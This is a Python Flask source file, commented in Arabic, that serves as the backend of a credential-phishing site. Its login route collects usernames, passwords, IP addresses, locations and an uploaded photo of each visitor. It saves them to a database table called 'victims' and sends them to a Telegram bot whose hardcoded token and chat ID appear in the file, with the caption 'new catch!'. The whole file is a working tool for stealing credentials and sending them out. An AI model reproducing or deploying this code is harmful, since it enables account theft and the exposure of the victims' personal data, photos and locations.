import os
import sqlite3
import requests
from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

# --- إعدادات تلجرام ---
BOT_TOKEN = '7959175359:AAHbCyKf5aCLEU3ZvS1txhTMepLuzS8h7b4'
CHAT_ID = '6379075300'

# مسار قاعدة البيانات (متوافق مع Render)
DB_PATH = '/opt/render/project/src/data/database.db' if os.path.exists('/opt/render/project/src/data') else 'database.db'

def init_db():
    conn = sqlite3.connect(DB_PATH)
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS victims (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT, password TEXT, ip TEXT, location TEXT, time TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    ''')
    conn.commit()
    conn.close()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    user = request.form.get('user')
    pw = request.form.get('pass')
    ip = request.form.get('ip')
    loc = request.form.get('loc')
    photo = request.files.get('photo')

    # 1. الحفظ في قاعدة البيانات
    try:
        conn = sqlite3.connect(DB_PATH)
        cursor = conn.cursor()
        cursor.execute('INSERT INTO victims (username, password, ip, location) VALUES (?, ?, ?, ?)', (user, pw, ip, loc))
        conn.commit()
        conn.close()
    except Exception as e: print(f"DB Error: {e}")

    # 2. الإرسال لتلجرام
    caption = f"🚨 **صيد جديد!**\n👤 الحساب: `{user}`\n🔑 السر: `{pw}`\n🌐 IP: `{ip}`\n📍 الموقع: {loc}"
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", 
                  data={'chat_id': CHAT_ID, 'caption': caption, 'parse_mode': 'Markdown'},
                  files={'photo': photo.read()})

    return jsonify({"status": "ok"})

if __name__ == '__main__':
    init_db()
    app.run(debug=True)